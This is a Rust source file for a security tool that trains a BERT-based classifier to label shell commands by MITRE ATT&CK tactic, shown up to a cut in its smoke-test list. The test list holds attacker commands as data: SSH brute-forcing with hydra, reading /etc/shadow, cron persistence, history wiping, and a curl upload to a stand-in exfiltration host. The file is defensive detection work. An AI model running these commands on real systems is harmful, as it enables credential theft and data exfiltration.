//! Pure-Rust training pipeline for BlackSpider's intent model.
//!
//! Supports full end-to-end neural fine-tuning of the MiniLM BERT transformer +
//! linear head in Candle (`VarMap` + `AdamW` + cross-entropy backpropagation),
//! followed by FISTA convex calibration of `blackspider-linear-v1` and empirical
//! Laplace-smoothed Markov transition estimation.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

use anyhow::{Context, Result, anyhow, bail, ensure};
use candle_core::{DType, Device, Tensor};
use candle_nn::{AdamW, Linear, Module, Optimizer, ParamsAdamW, VarBuilder, VarMap};
use candle_transformers::models::bert::{BertModel, Config as BertConfig};
use indexmap::IndexMap;
use serde::{Deserialize, Serialize};
use tokenizers::{Tokenizer, TruncationParams};

use crate::classifier::IntentClassifier;
use crate::embedding::{EmbeddingModel, Pooling};
use crate::intent::IntentService;
use crate::mitre::MitreData;
use crate::transition::TransitionModel;

pub const DEFAULT_CORPUS_JSONL: &str = include_str!("../data/intent_training_corpus.jsonl");
const PINNED_MITRE_JSON: &str = include_str!("../data/mitre_attack_pinned_v15_1.json");
const LAMBDA_CANDIDATES: &[f64] = &[1e-4, 5e-4, 1e-3, 5e-3, 1e-2, 5e-2];
const CV_FOLDS: usize = 5;
const FINE_TUNE_EPOCHS: usize = 8;
const BATCH_SIZE: usize = 24;

#[derive(Debug, Clone, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
enum CorpusLine {
    Command { tactic: String, cmd: String },
    Session { tactics: Vec<String> },
}

#[derive(Debug, Clone)]
pub struct TrainingExample {
    pub tactic: String,
    pub cmd: String,
}

#[derive(Debug, Clone)]
pub struct ParsedCorpus {
    pub examples: Vec<TrainingExample>,
    pub sessions: Vec<Vec<String>>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ClassMetrics {
    pub tactic_id: String,
    pub support: usize,
    pub precision: f64,
    pub recall: f64,
    pub f1: f64,
}

#[derive(Debug, Clone, Serialize)]
pub struct TrainingReport {
    pub examples_total: usize,
    pub sessions_total: usize,
    pub embedding_dim: usize,
    pub classes: Vec<String>,
    pub full_bert_fine_tuned: bool,
    pub fine_tune_epochs: usize,
    pub frozen_val_accuracy: f64,
    pub frozen_val_macro_f1: f64,
    pub finetuned_val_accuracy: f64,
    pub finetuned_val_macro_f1: f64,
    pub selected_l2_lambda: f64,
    pub cv_folds: usize,
    pub cv_accuracy: f64,
    pub cv_macro_f1: f64,
    pub train_accuracy: f64,
    pub per_class_cv: Vec<ClassMetrics>,
    pub model_weights_path: String,
    pub classifier_path: String,
    pub transition_matrix_path: String,
    pub mitre_bundle_path: String,
    pub smoke_predictions: Vec<SmokePrediction>,
}

#[derive(Debug, Clone, Serialize)]
pub struct SmokePrediction {
    pub command: String,
    pub predicted_tactic_id: String,
    pub predicted_tactic_name: Option<String>,
    pub confidence: f64,
}

#[derive(Debug, Serialize)]
struct ClassifierArtifact {
    format: &'static str,
    mode: &'static str,
    classes: Vec<String>,
    coef: Vec<Vec<f64>>,
    intercept: Vec<f64>,
}

#[derive(Debug, Clone)]
pub struct TrainConfig {
    pub corpus_path: Option<PathBuf>,
    pub model_dir: PathBuf,
    pub out_classifier: PathBuf,
    pub out_transitions: PathBuf,
    pub out_mitre: PathBuf,
    pub fine_tune_bert: bool,
    pub epochs: usize,
}

pub fn parse_corpus(text: &str) -> Result<ParsedCorpus> {
    let mut examples = Vec::new();
    let mut sessions = Vec::new();
    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let rec: CorpusLine = serde_json::from_str(trimmed)
            .with_context(|| format!("parsing corpus line {}", idx + 1))?;
        match rec {
            CorpusLine::Command { tactic, cmd } => {
                ensure!(!tactic.trim().is_empty(), "empty tactic on line {}", idx + 1);
                ensure!(!cmd.trim().is_empty(), "empty cmd on line {}", idx + 1);
                examples.push(TrainingExample { tactic, cmd });
            }
            CorpusLine::Session { tactics } => {
                if tactics.len() >= 2 {
                    sessions.push(tactics);
                }
            }
        }
    }
    ensure!(!examples.is_empty(), "training corpus contains no command examples");
    Ok(ParsedCorpus { examples, sessions })
}

struct LinearWeights {
    coef: Vec<Vec<f64>>,
    intercept: Vec<f64>,
}

fn softmax_into(logits: &[f64], probs: &mut [f64]) {
    let max = logits.iter().copied().fold(f64::NEG_INFINITY, f64::max);
    let mut sum = 0.0;
    for (p, &z) in probs.iter_mut().zip(logits) {
        let e = (z - max).exp();
        *p = e;
        sum += e;
    }
    let inv = 1.0 / sum.max(1e-15);
    for p in probs.iter_mut() {
        *p *= inv;
    }
}

fn eval_loss_only(
    w: &[Vec<f64>],
    b: &[f64],
    features: &[Vec<f64>],
    labels: &[usize],
    l2_lambda: f64,
) -> f64 {
    let n_classes = w.len();
    let mut logits = vec![0.0_f64; n_classes];
    let mut probs = vec![0.0_f64; n_classes];
    let mut data_loss = 0.0;
    for (x, &y_true) in features.iter().zip(labels) {
        for c in 0..n_classes {
            let mut z = b[c];
            for (wj, &xj) in w[c].iter().zip(x) {
                z += wj * xj;
            }
            logits[c] = z;
        }
        softmax_into(&logits, &mut probs);
        data_loss -= probs[y_true].max(1e-15).ln();
    }
    let reg_loss: f64 = w
        .iter()
        .flat_map(|row| row.iter())
        .map(|&v| 0.5 * l2_lambda * v * v)
        .sum();
    data_loss / (features.len() as f64) + reg_loss
}

/// Fits L2-regularized multinomial logistic regression via FISTA with Armijo backtracking
/// and gradient-based adaptive restart.
fn fit_multinomial_logistic(
    features: &[Vec<f64>],
    labels: &[usize],
    n_classes: usize,
    l2_lambda: f64,
    max_iters: usize,
) -> Result<LinearWeights> {
    ensure!(!features.is_empty(), "cannot train on empty dataset");
    let n = features.len();
    let dim = features[0].len();
    ensure!(dim > 0, "feature dimension must be > 0");
    ensure!(labels.len() == n, "feature/label count mismatch");

    let mut w = vec![vec![0.0_f64; dim]; n_classes];
    let mut b = vec![0.0_f64; n_classes];
    let mut y_w = w.clone();
    let mut y_b = b.clone();
    let mut w_next = w.clone();
    let mut b_next = b.clone();

    let mut grad_w = vec![vec![0.0_f64; dim]; n_classes];
    let mut grad_b = vec![0.0_f64; n_classes];
    let mut logits = vec![0.0_f64; n_classes];
    let mut probs = vec![0.0_f64; n_classes];

    let inv_n = 1.0 / (n as f64);
    let mut lr = 4.0_f64;
    let mut t = 1.0_f64;

    for _iter in 0..max_iters {
        for row in &mut grad_w {
            row.fill(0.0);
        }
        grad_b.fill(0.0);
        let mut data_loss = 0.0;

        for (x, &y_true) in features.iter().zip(labels) {
            for c in 0..n_classes {
                let mut z = y_b[c];
                for (wj, &xj) in y_w[c].iter().zip(x) {
                    z += wj * xj;
                }
                logits[c] = z;
            }
            softmax_into(&logits, &mut probs);
            data_loss -= probs[y_true].max(1e-15).ln();

            for c in 0..n_classes {
                let err = probs[c] - if c == y_true { 1.0 } else { 0.0 };
                grad_b[c] += err * inv_n;
                let gw_c = &mut grad_w[c];
                for (j, &xj) in x.iter().enumerate() {
                    gw_c[j] += err * xj * inv_n;
                }
            }
        }

        let mut reg_loss = 0.0;
        let mut grad_norm_sq = 0.0;
        for c in 0..n_classes {
            grad_norm_sq += grad_b[c] * grad_b[c];
            for j in 0..dim {
                let weight = y_w[c][j];
                reg_loss += 0.5 * l2_lambda * weight * weight;
                grad_w[c][j] += l2_lambda * weight;
                grad_norm_sq += grad_w[c][j] * grad_w[c][j];
            }
        }
        let loss_y = data_loss * inv_n + reg_loss;
        if grad_norm_sq < 1e-10 {
            w = y_w;
            b = y_b;
            break;
        }

        // Backtracking Armijo line search from (y_w, y_b).
        let mut step = (lr * 1.25).min(8.0);
        for _ in 0..24 {
            for c in 0..n_classes {
                b_next[c] = y_b[c] - step * grad_b[c];
                for j in 0..dim {
                    w_next[c][j] = y_w[c][j] - step * grad_w[c][j];
                }
            }
            let cand_loss = eval_loss_only(&w_next, &b_next, features, labels, l2_lambda);
            if cand_loss <= loss_y - 0.5 * step * grad_norm_sq {
                break;
            }
            step *= 0.5;
        }
        lr = step.max(1e-4);

        // Gradient-based adaptive restart: reset momentum if gradient opposes step direction.
        let mut dot = 0.0;
        for c in 0..n_classes {
            dot += (y_b[c] - b_next[c]) * (b_next[c] - b[c]);
            for j in 0..dim {
                dot += (y_w[c][j] - w_next[c][j]) * (w_next[c][j] - w[c][j]);
            }
        }

        if dot > 0.0 {
            t = 1.0;
            y_w = w_next.clone();
            y_b = b_next.clone();
        } else {
            let t_next = 0.5 * (1.0 + (1.0 + 4.0 * t * t).sqrt());
            let beta = (t - 1.0) / t_next;
            for c in 0..n_classes {
                y_b[c] = b_next[c] + beta * (b_next[c] - b[c]);
                for j in 0..dim {
                    y_w[c][j] = w_next[c][j] + beta * (w_next[c][j] - w[c][j]);
                }
            }
            t = t_next;
        }

        std::mem::swap(&mut w, &mut w_next);
        std::mem::swap(&mut b, &mut b_next);
    }

    Ok(LinearWeights { coef: w, intercept: b })
}

fn predict_class(weights: &LinearWeights, x: &[f64]) -> usize {
    let mut best = 0usize;
    let mut best_z = f64::NEG_INFINITY;
    for (c, (row, &bias)) in weights.coef.iter().zip(&weights.intercept).enumerate() {
        let mut z = bias;
        for (w, &xj) in row.iter().zip(x) {
            z += w * xj;
        }
        if z > best_z {
            best_z = z;
            best = c;
        }
    }
    best
}

fn compute_metrics(
    classes: &[String],
    y_true: &[usize],
    y_pred: &[usize],
) -> (f64, f64, Vec<ClassMetrics>) {
    let k = classes.len();
    let mut tp = vec![0usize; k];
    let mut fp = vec![0usize; k];
    let mut fn_ = vec![0usize; k];
    let mut correct = 0usize;

    for (&yt, &yp) in y_true.iter().zip(y_pred) {
        if yt == yp {
            correct += 1;
            tp[yt] += 1;
        } else {
            fp[yp] += 1;
            fn_[yt] += 1;
        }
    }

    let mut per_class = Vec::with_capacity(k);
    let mut f1_sum = 0.0;
    for c in 0..k {
        let support = tp[c] + fn_[c];
        let prec = if tp[c] + fp[c] > 0 {
            tp[c] as f64 / (tp[c] + fp[c]) as f64
        } else {
            0.0
        };
        let rec = if support > 0 {
            tp[c] as f64 / support as f64
        } else {
            0.0
        };
        let f1 = if prec + rec > 0.0 {
            2.0 * prec * rec / (prec + rec)
        } else {
            0.0
        };
        f1_sum += f1;
        per_class.push(ClassMetrics {
            tactic_id: classes[c].clone(),
            support,
            precision: round4(prec),
            recall: round4(rec),
            f1: round4(f1),
        });
    }

    let accuracy = if y_true.is_empty() {
        0.0
    } else {
        correct as f64 / y_true.len() as f64
    };
    let macro_f1 = if k == 0 { 0.0 } else { f1_sum / (k as f64) };
    (round4(accuracy), round4(macro_f1), per_class)
}

fn round4(x: f64) -> f64 {
    (x * 1e4).round() / 1e4
}

fn stratified_fold_assignments(labels: &[usize], n_classes: usize, folds: usize) -> Vec<usize> {
    let mut class_seen = vec![0usize; n_classes];
    let mut fold_of = vec![0usize; labels.len()];
    for (idx, &y) in labels.iter().enumerate() {
        fold_of[idx] = class_seen[y] % folds;
        class_seen[y] += 1;
    }
    fold_of
}

struct TokenizedItem {
    ids: Vec<u32>,
    type_ids: Vec<u32>,
    mask: Vec<u32>,
    label: usize,
}

fn batch_tensors(
    items: &[&TokenizedItem],
    pad_id: u32,
    device: &Device,
) -> Result<(Tensor, Tensor, Tensor, Tensor)> {
    let b = items.len();
    let max_len = items.iter().map(|it| it.ids.len()).max().unwrap_or(1).max(1);
    let mut flat_ids = Vec::with_capacity(b * max_len);
    let mut flat_types = Vec::with_capacity(b * max_len);
    let mut flat_mask = Vec::with_capacity(b * max_len);
    let mut flat_labels = Vec::with_capacity(b);

    for it in items {
        let len = it.ids.len();
        flat_ids.extend_from_slice(&it.ids);
        flat_ids.resize(flat_ids.len() + (max_len - len), pad_id);

        flat_types.extend_from_slice(&it.type_ids);
        flat_types.resize(flat_types.len() + (max_len - len), 0);

        flat_mask.extend_from_slice(&it.mask);
        flat_mask.resize(flat_mask.len() + (max_len - len), 0);

        flat_labels.push(it.label as u32);
    }

    Ok((
        Tensor::from_vec(flat_ids, (b, max_len), device)?,
        Tensor::from_vec(flat_types, (b, max_len), device)?,
        Tensor::from_vec(flat_mask, (b, max_len), device)?,
        Tensor::from_vec(flat_labels, b, device)?,
    ))
}

fn forward_sentence_embeddings(
    bert: &BertModel,
    input_ids: &Tensor,
    token_type_ids: &Tensor,
    attention_mask: &Tensor,
    pooling: Pooling,
    normalize: bool,
) -> Result<Tensor> {
    let hidden = bert.forward(input_ids, token_type_ids, Some(attention_mask))?;
    let pooled = match pooling {
        Pooling::Cls => hidden.narrow(1, 0, 1)?.squeeze(1)?,
        Pooling::Mean => {
            let mask_f = attention_mask.to_dtype(DType::F32)?;
            let mask_3d = mask_f.unsqueeze(2)?;
            let summed = hidden.broadcast_mul(&mask_3d)?.sum(1)?;
            let counts = mask_f.sum_keepdim(1)?.clamp(1e-9, f64::MAX)?;
            summed.broadcast_div(&counts)?
        }
    };
    if !normalize {
        return Ok(pooled);
    }
    let sq = pooled.sqr()?.sum_keepdim(1)?;
    let norm = (sq + 1e-12)?.sqrt()?;
    Ok(pooled.broadcast_div(&norm)?)
}

fn eval_bert_head_batch(
    bert: &BertModel,
    head: &Linear,
    items: &[&TokenizedItem],
    pad_id: u32,
    pooling: Pooling,
    normalize: bool,
    classes: &[String],
) -> Result<(f64, f64)> {
    let mut y_true = Vec::with_capacity(items.len());
    let mut y_pred = Vec::with_capacity(items.len());
    for chunk in items.chunks(BATCH_SIZE) {
        let (ids, types, mask, _) = batch_tensors(chunk, pad_id, &bert.device)?;
        let emb = forward_sentence_embeddings(bert, &ids, &types, &mask, pooling, normalize)?;
        let logits = head.forward(&emb)?;
        let preds = logits.argmax(1)?.to_vec1::<u32>()?;
        for (item, pred) in chunk.iter().zip(preds) {
            y_true.push(item.label);
            y_pred.push(pred as usize);
        }
    }
    let (acc, macro_f1, _) = compute_metrics(classes, &y_true, &y_pred);
    Ok((acc, macro_f1))
}

struct FineTuneOutcome {
    fine_tuned: bool,
    epochs_ran: usize,
    frozen_val_acc: f64,
    frozen_val_f1: f64,
    best_val_acc: f64,
    best_val_f1: f64,
}

#[allow(clippy::too_many_arguments)]
fn fine_tune_full_bert(
    model_dir: &Path,
    base_weights_path: &Path,
    examples: &[TrainingExample],
    labels: &[usize],
    fold_of: &[usize],
    classes: &[String],
    init_weights: &LinearWeights,
    frozen_val_acc: f64,
    frozen_val_f1: f64,
    epochs: usize,
) -> Result<FineTuneOutcome> {
    let device = Device::Cpu;
    let config_text = fs::read_to_string(model_dir.join("config.json"))
        .with_context(|| format!("reading {}/config.json", model_dir.display()))?;
    let bert_config: BertConfig = serde_json::from_str(&config_text)?;
    let pad_id = bert_config.pad_token_id as u32;
    let max_len = EmbeddingModel::read_max_seq_len(model_dir, &bert_config);
    let (pooling, normalize) = EmbeddingModel::read_pipeline(model_dir)?;

    let mut tokenizer = Tokenizer::from_file(model_dir.join("tokenizer.json"))
        .map_err(|e| anyhow!("loading tokenizer.json: {e}"))?;
    tokenizer
        .with_truncation(Some(TruncationParams { max_length: max_len, ..Default::default() }))
        .map_err(|e| anyhow!("configuring truncation: {e}"))?;
    tokenizer.with_padding(None);

    let mut tokenized = Vec::with_capacity(examples.len());
    for (ex, &label) in examples.iter().zip(labels) {
        let enc = tokenizer
            .encode(ex.cmd.as_str(), true)
            .map_err(|e| anyhow!("tokenizing {:?}: {e}", ex.cmd))?;
        tokenized.push(TokenizedItem {
            ids: enc.get_ids().to_vec(),
            type_ids: enc.get_type_ids().to_vec(),
            mask: enc.get_attention_mask().to_vec(),
            label,
        });
    }

    let train_indices: Vec<usize> = (0..tokenized.len()).filter(|&i| fold_of[i] != 0).collect();
    let val_items: Vec<&TokenizedItem> = tokenized
        .iter()
        .enumerate()
        .filter(|(i, _)| fold_of[*i] == 0)
        .map(|(_, it)| it)
        .collect();

    let mut bert_varmap = VarMap::new();
    let bert_vb = VarBuilder::from_varmap(&bert_varmap, DType::F32, &device);
    let bert = BertModel::load(bert_vb, &bert_config).context("constructing trainable BertModel")?;
    bert_varmap
        .load(base_weights_path)
        .with_context(|| format!("loading base weights {}", base_weights_path.display()))?;

    // Fine-tune all 6 Transformer encoder blocks + LayerNorm; keep lexical WordPiece table stable.
    let bert_vars: Vec<_> = {
        let data = bert_varmap.data().lock().unwrap();
        data.iter()
            .filter(|(name, _)| name.starts_with("encoder.") || name.starts_with("embeddings.LayerNorm."))
            .map(|(_, var)| var.clone())
            .collect()
    };

    let n_classes = classes.len();
    let dim = bert_config.hidden_size;
    let mut head_varmap = VarMap::new();
    let w_var = head_varmap.get(
        (n_classes, dim),
        "weight",
        candle_nn::Init::Const(0.0),
        DType::F32,
        &device,
    )?;
    let b_var = head_varmap.get(
        n_classes,
        "bias",
        candle_nn::Init::Const(0.0),
        DType::F32,
        &device,
    )?;
    let flat_w: Vec<f32> = init_weights
        .coef
        .iter()
        .flat_map(|row| row.iter().map(|&v| v as f32))
        .collect();
    let flat_b: Vec<f32> = init_weights.intercept.iter().map(|&v| v as f32).collect();
    head_varmap.set_one("weight", Tensor::from_vec(flat_w, (n_classes, dim), &device)?)?;
    head_varmap.set_one("bias", Tensor::from_vec(flat_b, n_classes, &device)?)?;
    let head = Linear::new(w_var, Some(b_var));

    let mut bert_opt = AdamW::new(
        bert_vars,
        ParamsAdamW { lr: 3e-5, weight_decay: 0.01, ..Default::default() },
    )?;
    let mut head_opt = AdamW::new(
        head_varmap.all_vars(),
        ParamsAdamW { lr: 1e-3, weight_decay: 0.005, ..Default::default() },
    )?;

    let (ep0_acc, ep0_f1) = eval_bert_head_batch(
        &bert,
        &head,
        &val_items,
        pad_id,
        pooling,
        normalize,
        classes,
    )?;
    eprintln!(
        "[train-intent] epoch 0/{}: baseline val_acc={:.4} val_macro_f1={:.4} (frozen={:.4}/{:.4})",
        epochs, ep0_acc, ep0_f1, frozen_val_acc, frozen_val_f1
    );

    let mut best_val_acc = frozen_val_acc.max(ep0_acc);
    let mut best_val_f1 = frozen_val_f1.max(ep0_f1);
    let mut improved = false;

    let best_ckpt_tmp = model_dir.join(".finetuned_best.safetensors.tmp");
    let mut order = train_indices.clone();
    let steps_per_epoch = order.len().div_ceil(BATCH_SIZE).max(1);
    let total_steps = (epochs * steps_per_epoch).max(1);
    let warmup_steps = steps_per_epoch.max(1);
    let mut global_step = 0usize;

    for epoch in 0..epochs {
        // Deterministic Fisher-Yates shuffle per epoch.
        let mut rng_state = 0x9E37_79B9_7F4A_7C15_u64 ^ ((epoch as u64 + 1).wrapping_mul(0xBF58_476D_1CE4_E5B9));
        for i in (1..order.len()).rev() {
            rng_state ^= rng_state << 13;
            rng_state ^= rng_state >> 7;
            rng_state ^= rng_state << 17;
            let j = (rng_state as usize) % (i + 1);
            order.swap(i, j);
        }

        let mut epoch_loss = 0.0_f64;
        let mut batches = 0usize;
        for chunk_idx in order.chunks(BATCH_SIZE) {
            global_step += 1;
            let lr_mult = if global_step <= warmup_steps {
                (global_step as f64) / (warmup_steps as f64)
            } else {
                let progress = ((global_step - warmup_steps) as f64)
                    / ((total_steps - warmup_steps).max(1) as f64);
                0.1 + 0.9 * 0.5 * (1.0 + (std::f64::consts::PI * progress).cos())
            };
            bert_opt.set_learning_rate(3e-5 * lr_mult);
            head_opt.set_learning_rate(1e-3 * lr_mult);

            let chunk: Vec<&TokenizedItem> = chunk_idx.iter().map(|&i| &tokenized[i]).collect();
            let (ids, types, mask, targets) = batch_tensors(&chunk, pad_id, &device)?;
            let emb = forward_sentence_embeddings(&bert, &ids, &types, &mask, pooling, normalize)?;
            let logits = head.forward(&emb)?;
            let loss = candle_nn::loss::cross_entropy(&logits, &targets)?;
            let loss_val = f64::from(loss.to_scalar::<f32>()?);
            let grads = loss.backward()?;
            bert_opt.step(&grads)?;
            head_opt.step(&grads)?;
            epoch_loss += loss_val;
            batches += 1;
        }

        let (val_acc, val_f1) = eval_bert_head_batch(
            &bert,
            &head,
            &val_items,
            pad_id,
            pooling,
            normalize,
            classes,
        )?;
        eprintln!(
            "[train-intent] epoch {}/{}: loss={:.4} val_acc={:.4} val_macro_f1={:.4}",
            epoch + 1,
            epochs,
            epoch_loss / (batches.max(1) as f64),
            val_acc,
            val_f1
        );

        if val_f1 > best_val_f1 + 1e-6
            || ((val_f1 - best_val_f1).abs() <= 1e-6 && val_acc > best_val_acc + 1e-6)
        {
            best_val_acc = val_acc;
            best_val_f1 = val_f1;
            bert_varmap.save(&best_ckpt_tmp)?;
            improved = true;
        }
    }

    let target_weights = model_dir.join("model.safetensors");
    if improved && best_ckpt_tmp.exists() {
        fs::rename(&best_ckpt_tmp, &target_weights)
            .with_context(|| format!("updating {}", target_weights.display()))?;
    } else if best_ckpt_tmp.exists() {
        let _ = fs::remove_file(&best_ckpt_tmp);
    }

    Ok(FineTuneOutcome {
        fine_tuned: improved,
        epochs_ran: epochs,
        frozen_val_acc,
        frozen_val_f1,
        best_val_acc,
        best_val_f1,
    })
}

/// Builds a Laplace-smoothed Markov transition matrix over session tactic sequences.
pub fn build_transition_matrix(
    sessions: &[Vec<String>],
    classes: &[String],
) -> IndexMap<String, IndexMap<String, f64>> {
    let mut counts: BTreeMap<String, BTreeMap<String, f64>> = BTreeMap::new();
    for from in classes {
        let mut row = BTreeMap::new();
        for to in classes {
            let prior = if from == to { 0.15 } else { 0.25 };
            row.insert(to.clone(), prior);
        }
        counts.insert(from.clone(), row);
    }

    for seq in sessions {
        for pair in seq.windows(2) {
            let from = &pair[0];
            let to = &pair[1];
            if let Some(row) = counts.get_mut(from)
                && let Some(cell) = row.get_mut(to)
            {
                *cell += 1.0;
            }
        }
    }

    let mut out = IndexMap::new();
    for (from, row) in counts {
        let total: f64 = row.values().sum();
        let mut pairs: Vec<(String, f64)> = row
            .into_iter()
            .map(|(to, cnt)| (to, round4(cnt / total.max(1e-12))))
            .collect();
        pairs.sort_by(|a, b| b.1.total_cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
        let norm_row: IndexMap<String, f64> = pairs.into_iter().collect();
        out.insert(from, norm_row);
    }
    out
}

fn write_pretty_json<T: Serialize>(path: &Path, value: &T) -> Result<()> {
    if let Some(parent) = path.parent()
        && !parent.as_os_str().is_empty()
    {
        fs::create_dir_all(parent)
            .with_context(|| format!("creating directory {}", parent.display()))?;
    }
    let json = serde_json::to_string_pretty(value)?;
    fs::write(path, json).with_context(|| format!("writing {}", path.display()))?;
    Ok(())
}

fn encode_all(embedder: &EmbeddingModel, examples: &[TrainingExample]) -> Result<Vec<Vec<f64>>> {
    let mut features = Vec::with_capacity(examples.len());
    for ex in examples {
        let emb = embedder
            .encode(&ex.cmd)
            .with_context(|| format!("encoding command {:?}", ex.cmd))?;
        features.push(emb.into_iter().map(f64::from).collect());
    }
    Ok(features)
}

fn select_cv_lambda(
    features: &[Vec<f64>],
    labels: &[usize],
    fold_of: &[usize],
    classes: &[String],
    folds: usize,
) -> Result<(f64, f64, f64, Vec<ClassMetrics>)> {
    let mut best_lambda = LAMBDA_CANDIDATES[0];
    let mut best_macro_f1 = -1.0;
    let mut best_acc = -1.0;
    let mut best_per_class = Vec::new();

    for &lambda in LAMBDA_CANDIDATES {
        let mut oof_preds = vec![0usize; features.len()];
        for fold in 0..folds {
            let mut train_x = Vec::new();
            let mut train_y = Vec::new();
            for (i, (&x_fold, &y)) in fold_of.iter().zip(labels).enumerate() {
                if x_fold != fold {
                    train_x.push(features[i].clone());
                    train_y.push(y);
                }
            }
            let weights = fit_multinomial_logistic(&train_x, &train_y, classes.len(), lambda, 1500)?;
            for (i, &x_fold) in fold_of.iter().enumerate() {
                if x_fold == fold {
                    oof_preds[i] = predict_class(&weights, &features[i]);
                }
            }
        }
        let (acc, macro_f1, per_class) = compute_metrics(classes, labels, &oof_preds);
        if macro_f1 > best_macro_f1 || ((macro_f1 - best_macro_f1).abs() < 1e-9 && acc > best_acc) {
            best_macro_f1 = macro_f1;
            best_acc = acc;
            best_lambda = lambda;
            best_per_class = per_class;
        }
    }

    Ok((best_lambda, best_acc, best_macro_f1, best_per_class))
}

/// Trains the full Rust intent pipeline (optional BERT transformer fine-tuning +
/// FISTA multinomial logistic regression + transition matrix) and verifies via `IntentService`.
pub fn train_intent_artifacts(cfg: &TrainConfig) -> Result<TrainingReport> {
    let corpus_text = match cfg.corpus_path.as_deref() {
        Some(path) => fs::read_to_string(path)
            .with_context(|| format!("reading corpus {}", path.display()))?,
        None => DEFAULT_CORPUS_JSONL.to_owned(),
    };
    let parsed = parse_corpus(&corpus_text)?;

    if !cfg.out_mitre.exists() {
        if let Some(parent) = cfg.out_mitre.parent()
            && !parent.as_os_str().is_empty()
        {
            fs::create_dir_all(parent)?;
        }
        fs::write(&cfg.out_mitre, PINNED_MITRE_JSON)
            .with_context(|| format!("writing {}", cfg.out_mitre.display()))?;
    }
    let mitre = MitreData::load(&cfg.out_mitre)?;

    let mut class_set = BTreeMap::<String, usize>::new();
    for ex in &parsed.examples {
        if !class_set.contains_key(&ex.tactic) {
            let next = class_set.len();
            class_set.insert(ex.tactic.clone(), next);
        }
    }
    let classes: Vec<String> = class_set.keys().cloned().collect();
    let class_to_idx: BTreeMap<String, usize> = classes
        .iter()
        .enumerate()
        .map(|(i, c)| (c.clone(), i))
        .collect();
    ensure!(classes.len() >= 2, "need at least 2 tactic classes to train");

    let labels: Vec<usize> = parsed.examples.iter().map(|ex| class_to_idx[&ex.tactic]).collect();
    let folds = CV_FOLDS.min(parsed.examples.len());
    let fold_of = stratified_fold_assignments(&labels, classes.len(), folds);

    // Keep an untouched backup of base pretrained MiniLM weights outside assets/
    // so Docker builds never package duplicate weights and repeated runs start cleanly.
    let live_weights = cfg.model_dir.join("model.safetensors");
    let cache_dir = if Path::new("target").is_dir() {
        PathBuf::from("target")
    } else {
        std::env::temp_dir()
    };
    let base_backup = cache_dir.join(".blackspider-minilm-base.safetensors");
    if live_weights.exists() && !base_backup.exists() {
        fs::create_dir_all(&cache_dir)?;
        fs::copy(&live_weights, &base_backup)
            .with_context(|| format!("backing up base weights to {}", base_backup.display()))?;
    } else if base_backup.exists() {
        fs::copy(&base_backup, &live_weights)
            .with_context(|| format!("restoring base weights from {}", base_backup.display()))?;
    }

    let base_embedder = EmbeddingModel::load(&cfg.model_dir)
        .with_context(|| format!("loading MiniLM model from {}", cfg.model_dir.display()))?;
    let base_features = encode_all(&base_embedder, &parsed.examples)?;
    let embedding_dim = base_features[0].len();

    // Evaluate frozen baseline on held-out fold 0 and initialize fine-tuning head from train split.
    let train_x: Vec<Vec<f64>> = base_features
        .iter()
        .enumerate()
        .filter(|(i, _)| fold_of[*i] != 0)
        .map(|(_, f)| f.clone())
        .collect();
    let train_y: Vec<usize> = labels
        .iter()
        .enumerate()
        .filter(|(i, _)| fold_of[*i] != 0)
        .map(|(_, &y)| y)
        .collect();
    let val_x: Vec<&Vec<f64>> = base_features
        .iter()
        .enumerate()
        .filter(|(i, _)| fold_of[*i] == 0)
        .map(|(_, f)| f)
        .collect();
    let val_y: Vec<usize> = labels
        .iter()
        .enumerate()
        .filter(|(i, _)| fold_of[*i] == 0)
        .map(|(_, &y)| y)
        .collect();

    let baseline_head_weights = fit_multinomial_logistic(&train_x, &train_y, classes.len(), 1e-3, 1500)?;
    let frozen_val_preds: Vec<usize> = val_x.iter().map(|x| predict_class(&baseline_head_weights, x)).collect();
    let (frozen_val_acc, frozen_val_f1, _) = compute_metrics(&classes, &val_y, &frozen_val_preds);
    drop(base_embedder);

    let ft_outcome = if cfg.fine_tune_bert && base_backup.exists() {
        let epochs = cfg.epochs.max(1);
        fine_tune_full_bert(
            &cfg.model_dir,
            &base_backup,
            &parsed.examples,
            &labels,
            &fold_of,
            &classes,
            &baseline_head_weights,
            frozen_val_acc,
            frozen_val_f1,
            epochs,
        )?
    } else {
        FineTuneOutcome {
            fine_tuned: false,
            epochs_ran: 0,
            frozen_val_acc,
            frozen_val_f1,
            best_val_acc: frozen_val_acc,
            best_val_f1: frozen_val_f1,
        }
    };

    // Reload final model via production EmbeddingModel::load and fit/calibrate final classifier.
    let final_embedder = EmbeddingModel::load(&cfg.model_dir)
        .with_context(|| format!("reloading MiniLM model from {}", cfg.model_dir.display()))?;
    let final_features = encode_all(&final_embedder, &parsed.examples)?;

    let (best_lambda, cv_accuracy, cv_macro_f1, per_class_cv) =
        select_cv_lambda(&final_features, &labels, &fold_of, &classes, folds)?;

    let final_weights =
        fit_multinomial_logistic(&final_features, &labels, classes.len(), best_lambda, 2000)?;
    let train_preds: Vec<usize> = final_features
        .iter()
        .map(|x| predict_class(&final_weights, x))
        .collect();
    let (train_accuracy, _, _) = compute_metrics(&classes, &labels, &train_preds);

    let artifact = ClassifierArtifact {
        format: "blackspider-linear-v1",
        mode: "multinomial",
        classes: classes.clone(),
        coef: final_weights.coef,
        intercept: final_weights.intercept,
    };
    write_pretty_json(&cfg.out_classifier, &artifact)?;
    let classifier = IntentClassifier::load(&cfg.out_classifier)?;

    let matrix = build_transition_matrix(&parsed.sessions, &classes);
    write_pretty_json(&cfg.out_transitions, &matrix)?;
    let transitions = TransitionModel::load(&cfg.out_transitions)?;

    // End-to-end Rust verification with IntentService across all 12 tactics.
    let mut service = IntentService::new(mitre, final_embedder, classifier, transitions);
    let smoke_cmds = [
        "hydra -l deploy -P /tmp/passwords.txt ssh://192.0.2.10",
        "python3 -c 'import os; print(os.getuid())'",
        "echo '*/5 * * * * /tmp/sync.sh' | crontab -",
        "sudo -l",
        "history -c && unset HISTFILE",
        "cat /etc/shadow",
        "whoami",
        "scp /tmp/tools.tar.gz ops@198.51.100.10:/tmp/",
        "tar -czf /tmp/webapp-backup.tar.gz /var/www/northstar-web",
        "curl -X POST -F 'file=@/tmp/webapp-backup.tar.gz' https://exfil.attacker.example/upload",
